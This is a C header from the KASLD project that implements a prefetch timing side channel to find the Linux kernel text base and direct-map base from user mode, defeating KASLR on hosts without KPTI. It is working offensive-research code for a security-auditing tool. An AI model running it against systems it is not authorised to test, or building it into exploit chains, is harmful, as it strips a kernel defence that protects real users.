// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Prefetch side-channel probe: the gating, pinning and voting that turn the
// timing arithmetic into a region base.
//
// prefetch_scan.h is the arithmetic — collect per-slot timings, find the left
// edge of a mapped run. Running it is not yet a working scan. A scan that
// resolves a base also has to establish that the CPU can be timed at all
// (rdtscp) and that kernel mappings are visible from user mode (KPTI off), hold
// the measuring thread on one core, repeat the sweep, and commit only a base
// that independent sweeps agree on. That layer lives here, so a component
// states its window and its wire contract and nothing else.
//
// Nothing here exits, and nothing here emits a result. Every refused
// precondition and every failed vote comes back as a reason for the caller to
// map onto its own disposition, so the same code serves a component that ends
// the process and a caller that has to carry on afterwards. For the same
// reason the affinity narrowing is paired: the scan pins while it measures and
// hands the caller's CPU mask back when it is done.
//
// The window — base, step and slot count — is the CALLER's: it is a property of
// the region and the architecture, not of the technique. The pass budgets,
// confirmation widths and corroboration rules below are the technique's, and
// are what a scan gets wrong when it is reimplemented from the arithmetic
// alone.
// ---
// <bcoles@gmail.com>

#ifndef KASLD_PREFETCH_PROBE_H
#define KASLD_PREFETCH_PROBE_H

#if !defined(__x86_64__) && !defined(__amd64__)
#error "prefetch_probe.h: x86_64 only"
#endif

#include "prefetch_scan.h"

#include <stdint.h>
#include <stdlib.h>
#include <string.h>

// ---------------------------------------------------------------------------
// Preconditions. Without rdtscp there is no timer to measure a page walk with;
// with KPTI the kernel pages are not in the userspace page tables at all, so
// there is no differential to measure. Neither is recoverable at runtime, and
// neither is a fault, so each is reported as its own reason rather than as a
// failed scan.
//
// An unestablished KPTI state does not gate the scan. Declining on it would
// cost a host whose KPTI is in fact off, and buys nothing: the scan cannot
// manufacture a base out of a differential that is not there -- an absent
// mapping reads flat, no edge is located, and the pass votes refuse to commit.
// So the unknown state proceeds and is narrated, and the price of being wrong
// is the time the scan takes.
// ---------------------------------------------------------------------------
enum prefetch_gate {
  PREFETCH_GATE_OK = 0,
  PREFETCH_GATE_NO_RDTSCP,
  PREFETCH_GATE_KPTI
};

/* Classify the preconditions. Kept separate from reading them so the ordering
 * — an unusable timer is reported ahead of an unmeasurable mapping — holds
 * without a CPU that exhibits either, and so the unknown state's answer is
 * stated in one place rather than per caller. */
__attribute__((unused)) static enum prefetch_gate
prefetch_gate_classify(int have_rdtscp, enum kpti_state kpti) {
  if (!have_rdtscp)
    return PREFETCH_GATE_NO_RDTSCP;
  switch (kpti) {
  case KPTI_ON:
    return PREFETCH_GATE_KPTI;
  case KPTI_OFF:
  case KPTI_UNKNOWN:
    break;
  }
  return PREFETCH_GATE_OK;
}

/* Read the preconditions off this CPU, narrate what was found, and return the
 * verdict. *vendor receives the detected vendor (CPU_VENDOR_*), which the
 * collectors and edge finders need whether the gate passed or not: the two
 * orientations (mapped reads SLOWER on AMD, FASTER elsewhere) are not
 * interchangeable. */
__attribute__((unused)) static enum prefetch_gate
prefetch_probe_gate(int *vendor) {
  int cpu = detect_cpu_vendor();
  enum kpti_state kpti = detect_kpti_state();
  enum prefetch_gate gate = prefetch_gate_classify(has_rdtscp(), kpti);

  if (vendor)
    *vendor = cpu;

  if (cpu == CPU_VENDOR_UNKNOWN)
    kasld_info("unknown CPU vendor, assuming Intel-like behavior");
  else
    kasld_info("%s CPU detected", cpu == CPU_VENDOR_AMD ? "AMD" : "Intel");

  switch (gate) {
  case PREFETCH_GATE_NO_RDTSCP:
    kasld_err("rdtscp instruction not supported on this CPU");
    break;
  case PREFETCH_GATE_KPTI:
    kasld_err("KPTI is enabled; prefetch side-channel is ineffective\n"
              "    (kernel pages unmapped from userspace page tables)");
    break;
  case PREFETCH_GATE_OK:
    if (kpti == KPTI_UNKNOWN)
      kasld_info("KPTI state not established; scanning anyway");
    else
      kasld_info("KPTI is not detected");
    break;
  }

  return gate;
}

// ---------------------------------------------------------------------------
// The window a scan sweeps: `slots` candidates of `step` bytes from `base`,
// timed into `times` (caller-owned, `slots` entries). Nothing here allocates:
// the buffer the timing loop writes into belongs to the caller, so a caller
// that must not allocate mid-run does not have to.
// ---------------------------------------------------------------------------
struct prefetch_window {
  uint64_t base;
  uint64_t step;
  size_t slots;
  uint64_t *times;
};

/* What to print while scanning. `verbose` prints each pass's base and the slot
 * profile of the FIRST pass; `profile` prints that profile for EVERY pass,
 * which is what shows why two passes disagreed. */
struct prefetch_diag {
  int verbose;
  int profile;
};

// ---------------------------------------------------------------------------
// Corroboration. A single sweep can be forged: a contention burst inflates a
// run of slots into a cluster that the edge finder reads as a mapped region.
// Being temporal rather than spatial, it does not recur at the same slots on
// the next sweep, so agreement across independent sweeps is what separates a
// mapping from noise — and it is the only guard a timing scan has against
// emitting a confident wrong address.
// ---------------------------------------------------------------------------

/* How many of results[0..n) equal `value`. */
static int prefetch_vote_count(const unsigned long *results, int n,
                               unsigned long value) {
  int i, count = 0;
  for (i = 0; i < n; i++)
    if (results[i] == value)
      count++;
  return count;
}

/* The value held by a strict majority of results[0..n), or 0 if no value is.
 * Boyer-Moore leaves a candidate that is a majority only if one exists, so the
 * verifying count is not redundant. A pass that located nothing votes 0 like
 * any other value, so a run where most passes found nothing returns 0 under the
 * same rule rather than by a special case. */
__attribute__((unused)) static unsigned long
prefetch_vote_majority(const unsigned long *results, int n) {
  unsigned long candidate = 0;
  int count = 0, i;

  for (i = 0; i < n; i++) {
    if (count == 0) {
      candidate = results[i];
      count = 1;
    } else if (results[i] == candidate) {
      count++;
    } else {
      count--;
    }
  }

  return prefetch_vote_count(results, n, candidate) > n / 2 ? candidate : 0;
}

/* The LOWEST value that at least two of values[0..n) agree on, or 0 if no two
 * agree. For a region base this is stronger than a majority: every pass that
 * truly locates the base reports that same slot, and a pass that misses it
 * lands HIGHER, because nothing real is mapped below a base. Two independent
 * detections of one slot out of a window of thousands is not coincidence. A
 * timing pass can still halt a slot or two BELOW the base where an unmapped
 * slot abuts the region and reads under the edge bound; the density check
 * rejects such a candidate, since its base slot does not read as mapped.
 *
 * Disagreement is therefore scatter, not a spread around the answer, and it
 * must not be reduced to its minimum: on a host where the differential is
 * neutralised every pass still returns some edge from noise, anywhere in the
 * window, including below the true base — so taking the lowest of those
 * fabricates a confident wrong base on every run. Fails closed instead.
 *
 * `values` is sorted in place. */
__attribute__((unused)) static unsigned long
prefetch_vote_lowest_corroborated(unsigned long *values, int n) {
  int i;

  /* Insertion sort: n is a pass count, not a data set. */
  for (i = 1; i < n; i++) {
    unsigned long key = values[i];
    int j = i - 1;
    while (j >= 0 && values[j] > key) {
      values[j + 1] = values[j];
      j--;
    }
    values[j + 1] = key;
  }

  for (i = 0; i + 1 < n; i++)
    if (values[i] == values[i + 1])
      return values[i];
  return 0;
}

// ---------------------------------------------------------------------------
// Kernel-text scan budget.
//
// A batched pass is far more expensive than a summed one — a whole batch of
// prefetches per slot rather than one timed prefetch — and on a slow page-walk
// host (an oversubscribed guest) a full window costs seconds. The batched
// signal is also stronger and more stable, so it needs fewer passes: its vote
// runs at most PREFETCH_TEXT_BATCH_PASSES and stops early once one base holds
// an unbeatable majority of them, while never committing on fewer than a
// majority.
//
// CONFIRM_K/M tune the AMD cluster confirmation to the ~15-slot kernel text
// block.
// ---------------------------------------------------------------------------
#define PREFETCH_TEXT_ITERATIONS 64
#define PREFETCH_TEXT_BATCH_ITERATIONS 10
#define PREFETCH_TEXT_PASSES 7
#define PREFETCH_TEXT_BATCH_PASSES 5
#define PREFETCH_TEXT_CONFIRM_K 5
#define PREFETCH_TEXT_CONFIRM_M 8

enum prefetch_text_result {
  PREFETCH_TEXT_FOUND = 0,
  PREFETCH_TEXT_NO_SIGNAL, /* no pass located a cluster at all */
  PREFETCH_TEXT_UNSTABLE   /* candidates located, none corroborated */
};

/* One vote: up to max_passes sweeps of the window, each reduced to a base, the
 * result being the base a majority of them agree on (0 if none). `batched`
 * selects the batched collector, a strong page-walk-latency amplifier, over the
 * single-prefetch sum; it applies to AMD only, whose mapped-reads-SLOWER
 * orientation the batched collector models. *n_found receives the number of
 * passes that located a cluster, which distinguishes a total absence of signal
 * from an unstable one. */
static unsigned long prefetch_text_vote(const struct prefetch_window *w,
                                        int vendor, int batched,
                                        const struct prefetch_diag *diag,
                                        int *n_found) {
  unsigned long results[PREFETCH_TEXT_PASSES];
  int use_batched = batched && vendor == CPU_VENDOR_AMD;
  int max_passes =
      use_batched ? PREFETCH_TEXT_BATCH_PASSES : PREFETCH_TEXT_PASSES;
  int iters =
      use_batched ? PREFETCH_TEXT_BATCH_ITERATIONS : PREFETCH_TEXT_ITERATIONS;
  int npasses = 0;
  int i;

  for (i = 0; i < max_passes; i++) {
    if (use_batched)
      prefetch_scan_collect_batched(w->times, w->slots, w->base, w->step,
                                    iters);
    else
      prefetch_scan_collect(w->times, w->slots, w->base, w->step, vendor,
                            iters);

    if (diag->profile || (diag->verbose && i == 0))
      prefetch_scan_dump(w->times, w->slots, w->base, w->step,
                         use_batched                ? "batch_min_cycles"
                         : vendor == CPU_VENDOR_AMD ? "sum_cycles"
                                                    : "min_cycles");

    long edge = use_batched
                    ? prefetch_scan_find_edge_batched(w->times, w->slots,
                                                      PREFETCH_TEXT_CONFIRM_K,
                                                      PREFETCH_TEXT_CONFIRM_M)
                    : prefetch_scan_find_edge(w->times, w->slots, vendor,
                                              PREFETCH_TEXT_CONFIRM_K,
                                              PREFETCH_TEXT_CONFIRM_M);
    results[i] =
        edge < 0 ? 0 : (unsigned long)(w->base + (uint64_t)edge * w->step);
    npasses = i + 1;

    if (diag->verbose)
      kasld_info("# pass %d: 0x%lx", i, results[i]);

    /* Batched early exit: stop once one base holds a majority the remaining
     * passes cannot overturn, so a clean signal pays only for the passes it
     * takes to corroborate. */
    if (use_batched && results[i] &&
        prefetch_vote_count(results, i + 1, results[i]) > max_passes / 2)
      break;
  }

  if (n_found) {
    *n_found = 0;
    for (i = 0; i < npasses; i++)
      if (results[i])
        (*n_found)++;
  }

  return prefetch_vote_majority(results, npasses);
}

/* Locate a kernel text base in the window. *addr receives the base on
 * PREFETCH_TEXT_FOUND and 0 otherwise; *passes_located receives the number of
 * passes of the LAST vote that located a cluster.
 *
 * The cheap single-prefetch sum runs first: it resolves the base on most AMD
 * parts, including the low-amplitude virtualized case, in milliseconds. Only
 * when it finds nothing does the batched collector follow — it recovers the
 * base where a single timed prefetch reads flat (microcode-mitigated AMD under
 * nested paging), at a cost of up to seconds on a slow page-walk host. */
__attribute__((unused)) static enum prefetch_text_result
prefetch_probe_text(const struct prefetch_window *w, int vendor,
                    const struct prefetch_diag *diag, unsigned long *addr,
                    int *passes_located) {
  struct cpu_pin pin;
  unsigned long found;
  int n_found = 0;

  pin_cpu_scoped(&pin);
  found = prefetch_text_vote(w, vendor, 0, diag, &n_found);
  if (!found && vendor == CPU_VENDOR_AMD)
    found = prefetch_text_vote(w, vendor, 1, diag, &n_found);
  unpin_cpu(&pin);

  if (addr)
    *addr = found;
  if (passes_located)
    *passes_located = n_found;

  if (found)
    return PREFETCH_TEXT_FOUND;
  return n_found == 0 ? PREFETCH_TEXT_NO_SIGNAL : PREFETCH_TEXT_UNSTABLE;
}

// ---------------------------------------------------------------------------
// Direct-map scan budget.
//
// A huge-page linear mapping produces a WEAKER differential than kernel text,
// so it needs many more iterations to accumulate the sub-quantum signal, and
// the marginal base slot is caught in only a fraction of passes. Hence many
// passes — each an independent chance to catch it — and a corroboration rule
// rather than a majority: a majority requirement would make MORE passes
// counterproductive, raising the bar the weak signal must clear.
// PREFETCH_DIRECTMAP_MIN_LOCATED is the floor below which there is too little
// signal to judge; at or above it, a failure to agree means scatter.
//
// CONFIRM_K/M are kept small (the block is contiguous) so a system with only a
// few GiB of RAM still confirms, while isolated scheduler outliers do not.
// ---------------------------------------------------------------------------
#define PREFETCH_DIRECTMAP_ITERATIONS 64
#define PREFETCH_DIRECTMAP_PASSES 11
#define PREFETCH_DIRECTMAP_MIN_LOCATED 3
#define PREFETCH_DIRECTMAP_CONFIRM_K 3
#define PREFETCH_DIRECTMAP_CONFIRM_M 4

// Density verification window, in slots: the base plus the slots just above it
// that a real linear map has mapped. Bounded by RAM size at use, so a small map
// is not judged against the unmapped slots above it.
#define PREFETCH_DIRECTMAP_VERIFY_WINDOW 8

enum prefetch_directmap_result {
  PREFETCH_DIRECTMAP_FOUND = 0,
  PREFETCH_DIRECTMAP_NO_SIGNAL,  /* no pass located an edge */
  PREFETCH_DIRECTMAP_WEAK,       /* too few passes located one to judge */
  PREFETCH_DIRECTMAP_INCOHERENT, /* edges located, no two agreed: scatter */
  PREFETCH_DIRECTMAP_SPARSE      /* agreed edge, but no dense map above it */
};

/* Is slot `idx` of `agg` mapped? Per-vendor orientation: on AMD a mapped slot
 * reads HIGHER (> 1.5x the baseline median), elsewhere it reads FASTER (below
 * the baseline->fastest midpoint). This is a one-sided test, where
 * prefetch_scan_find_edge crosses the baseline band on both sides: a page whose
 * translation is not cached reads SLOWER than unmapped, and that case reads
 * here as unmapped, so a direct-map profile carrying such a band declines at
 * the density check below rather than confirming. Declining costs coverage and
 * not correctness, since the finder returns a slot that reads fast. */
static int prefetch_directmap_slot_mapped(const uint64_t *agg, size_t idx,
                                          int vendor, uint64_t median,
                                          uint64_t vmin) {
  if (vendor == CPU_VENDOR_AMD)
    return agg[idx] > median + median / 2;
  return agg[idx] < median - (median - vmin) / 2;
}

/* Does slot `base` of `agg` begin a DENSE mapped run? Corroboration proves an
 * edge is stable, not that it is the linear map's floor: where the differential
 * is neutralised, the profile is a sparse scatter of mapped slots whose lowest
 * confirmed cluster sits partway UP the real map (the true dense floor reads at
 * baseline), and every pass makes the same mistake, so agreement alone trusts
 * it. A real map has its base slot and (nearly) all of the slots above it
 * mapped; this requires the base plus >= 3/4 of a window above it, bounded by
 * `ram_bytes` (0 when unknown, which leaves the full window in force).
 *
 * `agg` is the cross-pass MINIMUM: a real dense map is mapped in every pass and
 * survives it, while a per-pass scatter of noise hits different slots each pass
 * and washes out. Returns 1 if plausible — including on allocation failure,
 * which fails open rather than dropping a corroborated base — and 0 if the
 * region is too sparse to be a floor. */
__attribute__((unused)) static int
prefetch_directmap_base_is_dense(const uint64_t *agg, size_t n, uint64_t step,
                                 int vendor, unsigned long ram_bytes,
                                 size_t base) {
  uint64_t *sorted = (uint64_t *)malloc(n * sizeof(uint64_t));
  uint64_t median, vmin;
  size_t window, need, mapped = 0, j;

  if (!sorted)
    return 1;
  memcpy(sorted, agg, n * sizeof(uint64_t));
  qsort(sorted, n, sizeof(uint64_t), prefetch_scan_cmp_u64);
  median = sorted[n / 2];
  vmin = sorted[0];
  free(sorted);

  /* The base slot maps low physical RAM, so it must itself be mapped. */
  if (!prefetch_directmap_slot_mapped(agg, base, vendor, median, vmin))
    return 0;

  window = PREFETCH_DIRECTMAP_VERIFY_WINDOW;
  if (ram_bytes && step) {
    size_t ram_slots = (size_t)(ram_bytes / step);
    if (ram_slots < window)
      window = ram_slots;
  }
  if (window < 1)
    window = 1;
  need = (window * 3 + 3) / 4; /* ceil(3/4 of the window) */

  for (j = 0; j < window && base + j < n; j++)
    if (prefetch_directmap_slot_mapped(agg, base + j, vendor, median, vmin))
      mapped++;
  return mapped >= need;
}

/* Locate the direct map's base in the window. *base receives it on
 * PREFETCH_DIRECTMAP_FOUND and 0 otherwise; *passes_located receives the number
 * of passes that located an edge, which separates no signal from a
 * corroboration failure. `agg` is a caller-owned accumulator of `w->slots`
 * entries, the cross-pass minimum the density check reads; `ram_bytes` bounds
 * that check's window and may be 0. */
__attribute__((unused)) static enum prefetch_directmap_result
prefetch_probe_directmap(const struct prefetch_window *w, uint64_t *agg,
                         int vendor, unsigned long ram_bytes,
                         const struct prefetch_diag *diag, unsigned long *base,
                         int *passes_located) {
  unsigned long results[PREFETCH_DIRECTMAP_PASSES];
  unsigned long edges[PREFETCH_DIRECTMAP_PASSES];
  unsigned long candidate;
  struct cpu_pin pin;
  size_t k;
  int i, found = 0;

  if (base)
    *base = 0;
  if (passes_located)
    *passes_located = 0;

  pin_cpu_scoped(&pin);

  for (k = 0; k < w->slots; k++)
    agg[k] = ~(uint64_t)0; /* cross-pass minimum accumulator */

  for (i = 0; i < PREFETCH_DIRECTMAP_PASSES; i++) {
    prefetch_scan_collect(w->times, w->slots, w->base, w->step, vendor,
                          PREFETCH_DIRECTMAP_ITERATIONS);
    for (k = 0; k < w->slots; k++)
      if (w->times[k] < agg[k])
        agg[k] = w->times[k];

    if (diag->profile || (diag->verbose && i == 0))
      prefetch_scan_dump(w->times, w->slots, w->base, w->step,
                         vendor == CPU_VENDOR_AMD ? "sum_cycles"
                                                  : "min_cycles");

    long edge = prefetch_scan_find_edge(w->times, w->slots, vendor,
                                        PREFETCH_DIRECTMAP_CONFIRM_K,
                                        PREFETCH_DIRECTMAP_CONFIRM_M);
    results[i] =
        edge < 0 ? 0 : (unsigned long)(w->base + (uint64_t)edge * w->step);

    if (diag->verbose)
      kasld_info("# pass %d: 0x%lx", i, results[i]);
  }

  unpin_cpu(&pin);

  for (i = 0; i < PREFETCH_DIRECTMAP_PASSES; i++)
    if (results[i])
      edges[found++] = results[i];
  if (passes_located)
    *passes_located = found;

  if (found < PREFETCH_DIRECTMAP_MIN_LOCATED)
    return found == 0 ? PREFETCH_DIRECTMAP_NO_SIGNAL : PREFETCH_DIRECTMAP_WEAK;

  candidate = prefetch_vote_lowest_corroborated(edges, found);
  if (!candidate)
    return PREFETCH_DIRECTMAP_INCOHERENT;

  if (!prefetch_directmap_base_is_dense(
          agg, w->slots, w->step, vendor, ram_bytes,
          (size_t)((candidate - w->base) / w->step)))
    return PREFETCH_DIRECTMAP_SPARSE;

  if (base)
    *base = candidate;
  return PREFETCH_DIRECTMAP_FOUND;
}

#endif /* KASLD_PREFETCH_PROBE_H */
